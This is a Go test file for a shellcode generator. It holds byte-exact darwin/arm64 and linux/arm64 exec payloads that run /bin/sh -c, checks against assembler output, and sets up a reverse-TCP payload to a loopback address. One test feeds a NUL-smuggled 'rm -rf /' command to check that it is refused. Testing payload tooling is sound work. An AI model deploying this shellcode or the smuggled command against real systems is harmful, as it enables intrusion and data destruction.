package scgen

// Known-answer tests for the AArch64 encoder and the darwin/arm64 exec payload.
//
// WHERE THE EXPECTED BYTES COME FROM — and this is the whole value of this file:
// they were produced by Apple's own assembler on an Apple Silicon host, not
// derived from the same field tables the encoder uses. Checking an encoder
// against its own reasoning proves nothing.
//
//	$ as -arch arm64 -o ref.o ref.s && otool -t -X ref.o
//
// The payload KAT below is the complete 66-byte output for the command "id",
// byte for byte identical to what that assembler emitted for the equivalent
// source. The same payload with a longer command was then EXECUTED: it exec'd
// /bin/sh -c, the command's exit code (7) came back through the harness and the
// file it was told to write appeared on disk. That is what Verified = "executed"
// refers to.

import (
	"bytes"
	"encoding/hex"
	"strings"
	"testing"
)

// Each expectation here is a line of `otool -t` output, byte-swapped into the
// order the CPU actually sees.
func TestEncoderMatchesAppleAssembler(t *testing.T) {
	cases := []struct {
		asm  string
		got  uint32
		want uint32
	}{
		{"adr  x0, +0x34", adr(0, 0x34), 0x100001a0},
		{"adr  x3, +0x38", adr(3, 0x38), 0x100001c3},
		{"adr  x4, +0x37", adr(4, 0x37), 0x700001a4},
		{"sub  sp, sp, #0x20", subSPImm(32), 0xd10083ff},
		{"stp  x0, x3, [sp]", stpSP(0, 3, 0), 0xa9000fe0},
		{"stp  x4, xzr, [sp,#16]", stpSP(4, regXZR, 16), 0xa9017fe4},
		{"mov  x1, sp", movFromSP(1), 0x910003e1},
		{"mov  x2, #0", movzImm(2, 0), 0xd2800002},
		{"mov  x16, #59", movzImm(16, 59), 0xd2800770},
		{"mov  x0, #1", movzImm(0, 1), 0xd2800020},
		{"mov  x16, #1", movzImm(16, 1), 0xd2800030},
		{"svc  #0x80", svcImm(0x80), 0xd4001001},
	}
	for _, c := range cases {
		if c.got != c.want {
			t.Errorf("%-24s encoder gives %08x, Apple's assembler gives %08x",
				c.asm, c.got, c.want)
		}
	}
}

// emit must produce little-endian words, because that is the order the CPU
// fetches them in. Getting this backwards produces bytes that disassemble
// beautifully in a hex editor and crash on the target.
func TestEmitIsLittleEndian(t *testing.T) {
	got := emit(nil, 0xd4001001)
	want := []byte{0x01, 0x10, 0x00, 0xd4}
	if !bytes.Equal(got, want) {
		t.Errorf("emit(0xd4001001) = % x, want % x", got, want)
	}
}

// The complete payload, against the assembler.
func TestDarwinARM64ExecMatchesAssembledReference(t *testing.T) {
	const wantHex = "a0010010c3010010a4010070ff8300d1e00f00a9e47f01a9e1030091020080d2" +
		"700780d2011000d4200080d2300080d2011000d42f62696e2f7368002d6300696400"
	want, err := hex.DecodeString(wantHex)
	if err != nil {
		t.Fatal(err)
	}
	res, err := Generate(Spec{OS: "darwin", Arch: "arm64", Payload: PayloadExec, Command: "id"})
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.Equal(res.Code, want) {
		t.Errorf("payload differs from the assembled reference\n got  %x\n want %x", res.Code, want)
		// Point at the first difference: a whole-payload hex diff is unreadable.
		for i := 0; i < len(want) && i < len(res.Code); i++ {
			if res.Code[i] != want[i] {
				t.Errorf("first difference at offset %d: got %02x, want %02x", i, res.Code[i], want[i])
				break
			}
		}
		if len(res.Code) != len(want) {
			t.Errorf("length %d, want %d", len(res.Code), len(want))
		}
	}
	if res.Verified != VerifiedExecuted {
		t.Errorf("darwin/arm64 reports %q; it has been executed and the tier should say so",
			res.Verified)
	}
}

// The string table must follow the code exactly, with no gap: the ADR offsets
// are computed from these lengths, so a stray padding byte would make every
// pointer point one byte short.
func TestStringTableLayoutIsContiguous(t *testing.T) {
	res, err := Generate(Spec{OS: "darwin", Arch: "arm64", Command: "whoami"})
	if err != nil {
		t.Fatal(err)
	}
	const codeLen = 13 * 4
	want := append([]byte("/bin/sh\x00-c\x00"), append([]byte("whoami"), 0)...)
	if got := res.Code[codeLen:]; !bytes.Equal(got, want) {
		t.Errorf("string table is %q, want %q", got, want)
	}
	if len(res.Code) != codeLen+len(want) {
		t.Errorf("payload is %d bytes, want %d", len(res.Code), codeLen+len(want))
	}
}

// The ADR offsets must track the command length, since the command sits at the
// end of a table whose earlier entries are fixed. A payload built for a short
// command and reused for a long one would point into the middle of the string.
func TestADROffsetsFollowTheCommandLength(t *testing.T) {
	for _, cmd := range []string{"a", "id", strings.Repeat("x", 200)} {
		res, err := Generate(Spec{OS: "darwin", Arch: "arm64", Command: cmd})
		if err != nil {
			t.Fatal(err)
		}
		// Decode the three ADRs and resolve them against the payload.
		for i, reg := range []int{0, 3, 4} {
			w := uint32(res.Code[i*4]) | uint32(res.Code[i*4+1])<<8 |
				uint32(res.Code[i*4+2])<<16 | uint32(res.Code[i*4+3])<<24
			if int(w&0x1F) != reg {
				t.Fatalf("cmd %q: instruction %d targets x%d, want x%d", cmd, i, w&0x1F, reg)
			}
			immlo := (w >> 29) & 3
			immhi := (w >> 5) & 0x7FFFF
			off := int(immhi<<2|immlo) + i*4
			if off < 0 || off >= len(res.Code) {
				t.Fatalf("cmd %q: ADR %d resolves to offset %d, outside a %d-byte payload",
					cmd, i, off, len(res.Code))
			}
			s := res.Code[off:]
			if n := bytes.IndexByte(s, 0); n >= 0 {
				s = s[:n]
			}
			want := []string{"/bin/sh", "-c", cmd}[i]
			if string(s) != want {
				t.Errorf("cmd %q: ADR %d points at %q, want %q", cmd, i, s, want)
			}
		}
	}
}

// A NUL in the command would truncate the payload silently, so it is refused.
func TestACommandWithANULIsRefused(t *testing.T) {
	_, err := Generate(Spec{OS: "darwin", Arch: "arm64", Command: "id\x00rm -rf /"})
	if err == nil {
		t.Fatal("a command containing a NUL was accepted; everything after it would be dropped " +
			"without a word")
	}
	if !strings.Contains(err.Error(), "NUL") {
		t.Errorf("the error does not mention the NUL: %v", err)
	}
}

// Bad bytes are REPORTED with offsets, not removed.
func TestBadBytesAreReportedNotRewritten(t *testing.T) {
	res, err := Generate(Spec{OS: "darwin", Arch: "arm64", Command: "id", BadBytes: []byte{0x00}})
	if err != nil {
		t.Fatal(err)
	}
	at, ok := res.BadFound["0x00"]
	if !ok || len(at) == 0 {
		t.Fatal("this payload is full of NULs and none were reported")
	}
	// And the payload must be UNCHANGED: a generator that quietly strips a byte
	// to satisfy a constraint hands back something that no longer runs.
	if bytes.IndexByte(res.Code, 0) < 0 {
		t.Error("the NULs were removed; the payload was rewritten behind the operator's back")
	}
	// Every reported offset must really hold that byte.
	for _, i := range at {
		if res.Code[i] != 0 {
			t.Errorf("offset %d reported as 0x00 but holds %02x", i, res.Code[i])
		}
	}
	// A byte that does not occur must not be reported at all.
	res2, _ := Generate(Spec{OS: "darwin", Arch: "arm64", Command: "id", BadBytes: []byte{0xFE}})
	if _, bad := res2.BadFound["0xfe"]; bad {
		t.Error("0xfe does not occur in this payload but was reported")
	}
}

// An unknown target must fail loudly and say what exists.
func TestUnknownTargetsFailWithTheAvailableList(t *testing.T) {
	// Targets that exist are added here as they are built; this list is the ones
	// that do NOT, and it shrinks as the matrix grows.
	for _, s := range []Spec{
		{OS: "windows", Arch: "amd64", Command: "calc"},
		{OS: "windows", Arch: "386", Command: "calc"},
		{OS: "darwin", Arch: "amd64", Command: "id"},
		{OS: "linux", Arch: "386", Command: "id"},
	} {
		_, err := Generate(s)
		if err == nil {
			t.Errorf("%s/%s was accepted; nothing here generates for it", s.OS, s.Arch)
			continue
		}
		if !strings.Contains(err.Error(), "darwin/arm64") {
			t.Errorf("%s/%s error does not name what IS available: %v", s.OS, s.Arch, err)
		}
	}
}

// Every target must carry a verification tier and rest-gaps. A payload shipped
// without either is the thing this package exists not to do.
func TestEveryTargetStatesItsVerificationAndGaps(t *testing.T) {
	for _, tgt := range Targets() {
		if tgt.Verified == "" {
			t.Errorf("%s/%s states no verification tier", tgt.OS, tgt.Arch)
		}
		if strings.TrimSpace(tgt.Note) == "" {
			t.Errorf("%s/%s has no note saying what that tier means", tgt.OS, tgt.Arch)
		}
		for _, p := range tgt.Payloads {
			// A payload may need more than a command. reverse-tcp embeds a
			// sockaddr_in, so it needs a literal address and a port — and it
			// REFUSES a hostname rather than resolving one here, which is why
			// this has to be supplied rather than defaulted inside Generate.
			spec := Spec{OS: tgt.OS, Arch: tgt.Arch, Payload: p, Command: "id"}
			if p == PayloadReverseTCP {
				spec.LHost, spec.LPort = "127.0.0.1", 4444
			}
			res, err := Generate(spec)
			if err != nil {
				t.Errorf("%s/%s %s is listed but does not generate: %v", tgt.OS, tgt.Arch, p, err)
				continue
			}
			if len(res.RestGaps) == 0 {
				t.Errorf("%s/%s %s returns no rest-gaps", tgt.OS, tgt.Arch, p)
			}
			if len(res.Listing) == 0 {
				t.Errorf("%s/%s %s returns no listing, so the bytes can only be trusted",
					tgt.OS, tgt.Arch, p)
			}
		}
	}
}

// The listing must describe the payload that was actually built: a stale listing
// is worse than none, because it is read instead of the bytes.
func TestTheListingMatchesTheBytes(t *testing.T) {
	res, err := Generate(Spec{OS: "darwin", Arch: "arm64", Command: "sw_vers"})
	if err != nil {
		t.Fatal(err)
	}
	joined := strings.Join(res.Listing, "\n")
	if !strings.Contains(joined, "sw_vers") {
		t.Error("the listing does not show the command that was embedded")
	}
	if !strings.Contains(joined, "SYS_execve") {
		t.Error("the listing does not name the syscall it makes")
	}
	// One listing line per instruction, plus the three string-table lines.
	const nIns = 13
	if len(res.Listing) != nIns+3 {
		t.Errorf("listing has %d lines for %d instructions and 3 strings", len(res.Listing), nIns)
	}
}

// The linux/arm64 payload, against the same assembler.
//
// The two stubs share their instruction sequence and differ only in the ABI —
// x8 and SVC #0 instead of x16 and SVC #0x80, and different syscall numbers. A
// separate KAT is what keeps "only the ABI differs" from becoming "we changed
// the constant and hoped".
func TestLinuxARM64ExecMatchesAssembledReference(t *testing.T) {
	const wantHex = "a0010010c3010010a4010070ff8300d1e00f00a9e47f01a9e1030091020080d2" +
		"a81b80d2010000d4200080d2a80b80d2010000d42f62696e2f7368002d6300696400"
	want, err := hex.DecodeString(wantHex)
	if err != nil {
		t.Fatal(err)
	}
	res, err := Generate(Spec{OS: "linux", Arch: "arm64", Payload: PayloadExec, Command: "id"})
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.Equal(res.Code, want) {
		t.Errorf("payload differs from the assembled reference\n got  %x\n want %x", res.Code, want)
		for i := 0; i < len(want) && i < len(res.Code); i++ {
			if res.Code[i] != want[i] {
				t.Errorf("first difference at offset %d: got %02x, want %02x", i, res.Code[i], want[i])
				break
			}
		}
	}
}

// The two arm64 stubs must differ ONLY where the ABI differs. If they diverge
// anywhere else, one of them was edited without the other.
func TestTheTwoARM64StubsDifferOnlyInTheirABI(t *testing.T) {
	d, err := Generate(Spec{OS: "darwin", Arch: "arm64", Command: "id"})
	if err != nil {
		t.Fatal(err)
	}
	l, err := Generate(Spec{OS: "linux", Arch: "arm64", Command: "id"})
	if err != nil {
		t.Fatal(err)
	}
	if len(d.Code) != len(l.Code) {
		t.Fatalf("different lengths: darwin %d, linux %d", len(d.Code), len(l.Code))
	}
	var diffs []int
	for i := range d.Code {
		if d.Code[i] != l.Code[i] {
			diffs = append(diffs, i)
		}
	}
	// Four instructions differ: the two syscall-number loads and the two traps,
	// at offsets 32..39 and 44..51. Byte-level that is at most 16 positions, and
	// all of them must fall inside those two instruction pairs.
	for _, i := range diffs {
		inSyscallLoad := (i >= 32 && i < 40) || (i >= 44 && i < 52)
		if !inSyscallLoad {
			t.Errorf("the stubs differ at offset %d, which is not part of a syscall number or "+
				"trap — one was changed without the other", i)
		}
	}
	if len(diffs) == 0 {
		t.Error("the two stubs are byte-identical, which cannot be right: the ABIs differ")
	}
}
